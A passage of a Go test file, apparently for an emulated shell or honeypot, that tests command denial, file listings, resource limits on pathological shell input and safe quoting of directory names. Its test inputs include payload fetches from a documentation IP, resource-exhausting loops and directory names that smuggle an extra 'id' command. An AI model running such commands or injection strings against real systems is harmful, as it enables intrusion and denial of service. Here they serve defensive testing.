		"rm -f loader.sh; crontab -l; rm -f x.sh": "bash: /usr/bin/crontab: Permission denied",
	} {
		assert.Equal(t, want, Denied(Parse(command), "root"), command)
	}
}

// A list of the model shows what the client made, and not what it removed.
func TestSession_Complete(t *testing.T) {
	files, _ := testFiles()
	s := fileSession(files, "root")
	assertSteps(t, s, []fileStep{{"cd /srv; mkdir /tmp/x; echo a > /tmp/m; echo b > /tmp/.h; rm -f /tmp/old", ""}})
	assert.Equal(t, "a  m  x  z", s.Complete(Parse("ls /tmp"), "a  old  z"))
	assert.Equal(t, "a\nm\nx\nz", s.Complete(Parse("ls /tmp"), "a\nold\nz"))
	assert.Equal(t, "m  x", s.Complete(Parse("ls /tmp"), ""))
	assert.Contains(t, s.Complete(Parse("ls -la /tmp"), "total 8\n-rw-r--r-- 1 root root 1 Jan  1 00:00 z"), " .h\n")
	assert.Equal(t, "a  z", s.Complete(Parse("ls"), "a  z"), "another directory")
	assert.Equal(t, "a  z", s.Complete(Parse("ls /tmp | cat"), "a  z"))
	assert.Equal(t, "ls: x: Permission denied", s.Complete(Parse("ls /tmp"), "ls: x: Permission denied"))
}

func TestPlay_Bounded(t *testing.T) {
	loop := "for i in 1 2 3 4 5 6 7 8 9; do "
	files, _ := testFiles()
	for _, command := range []string{
		strings.Repeat("if true; then ", 3000), strings.Repeat("(", 3000), strings.Repeat("$((", 3000), strings.Repeat("x=$(", 3000),
		strings.Repeat(loop, 10) + "x=$i;" + strings.Repeat("done;", 10), "while :; do :; done", "while :; do x=$x$x$x; done; wget http://192.0.2.10/a",
		`x=aaaaaaaaaaaaaaaa; ` + strings.Repeat("x=$x$x$x$x; ", 40) + "echo $x", "a='eval $a'; eval $a",
		"while :; do sh -c 'while :; do :; done'; done", "case " + strings.Repeat("a", 8000) + " in " + strings.Repeat("*a", 4000) + "b) ls;; esac",
		"while :; do echo aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa; done", strings.Repeat("A=1; ", 5000), "for i in " + strings.Repeat("a ", 9000) + "; do touch $i; done",
		"while :; do curl -s -o /tmp/a http://192.0.2.10/a; done", "x=9223372036854775807; echo $((x*x-1)); echo $((-x-1)); echo $((1/0))",
		"echo $((" + strings.Repeat("-", 100) + "1))", "sleep 999999999; sleep NaN; sleep Inf", "${", "${x", "`", "$(`", "<(", "a <(", "x=<(ls", ">&", "[[ ", "case", "for",
	} {
		started := time.Now()
		s := fileSession(files, "root")
		s.Static(Parse(command), testTime)
		s.LastResort(Parse(command), testTime)
		assert.LessOrEqual(t, s.TakeDelay(), maxDelay)
		assert.GreaterOrEqual(t, s.TakeDelay(), time.Duration(0))
		assert.LessOrEqual(t, len(s.variables), maxVariables)
		assert.Less(t, time.Since(started), 2*time.Second, "%.60s", command)
	}

	s := fileSession(files, "root")
	for i := range 3 * maxVariables {
		s.Static(Parse(fmt.Sprintf("v%d=%s", i, strings.Repeat("x", i*20))), testTime)
	}
	assert.Len(t, s.variables, maxVariables)
	for _, v := range s.variables {
		assert.LessOrEqual(t, len(v.text), maxVariableBytes)
	}
	assertUnknown(t, s, "echo $v190", "echo $v60")
}

// Whatever a directory is called, it is one word in one line.
func TestSession_DirectoryCommand(t *testing.T) {
	s := testSession(LevelHost, "admin")
	assert.Equal(t, "cd", s.DirectoryCommand())
	for directory, want := range map[string]string{
		"/tmp": "cd /tmp", "/tmp/a b": "cd '/tmp/a b'", "/tmp/it's; id": `cd '/tmp/it'\''s; id'`, "/tmp/$(id)": "cd '/tmp/$(id)'",
		"/tmp/a\nid": `cd $'/tmp/a\x0aid'`, "/tmp/'\\\x1b": `cd $'/tmp/\'\\\x1b'`, "/tmp/\u2028x": `cd $'/tmp/\xe2\x80\xa8x'`, "/tmp/\xff": `cd $'/tmp/\xff'`,
	} {
		s.directory = directory
		got := s.DirectoryCommand()
		assert.Equal(t, want, got)
		assert.NotContains(t, got, "\n")
	}
	s.lost = true
	assert.Empty(t, s.DirectoryCommand())
}

// Only the installation knows how large a download is.
func TestSizeOf_Private(t *testing.T) {
	p, err := persona.ImplicitFor(nil)
	require.NoError(t, err)
	one := NewSession(persona.HostFor(p.Live(), "web01"), LevelHost, "root")
	two := NewSession(persona.HostFor(p.Live(), "db01"), LevelHost, "admin")
	l, _ := parseLocation(shelltest.URL)
	assert.Equal(t, one.sizeOf(l), two.sizeOf(l), "on every service")
	assert.GreaterOrEqual(t, one.sizeOf(l), 900)
	assert.LessOrEqual(t, one.sizeOf(l), 9000)
}
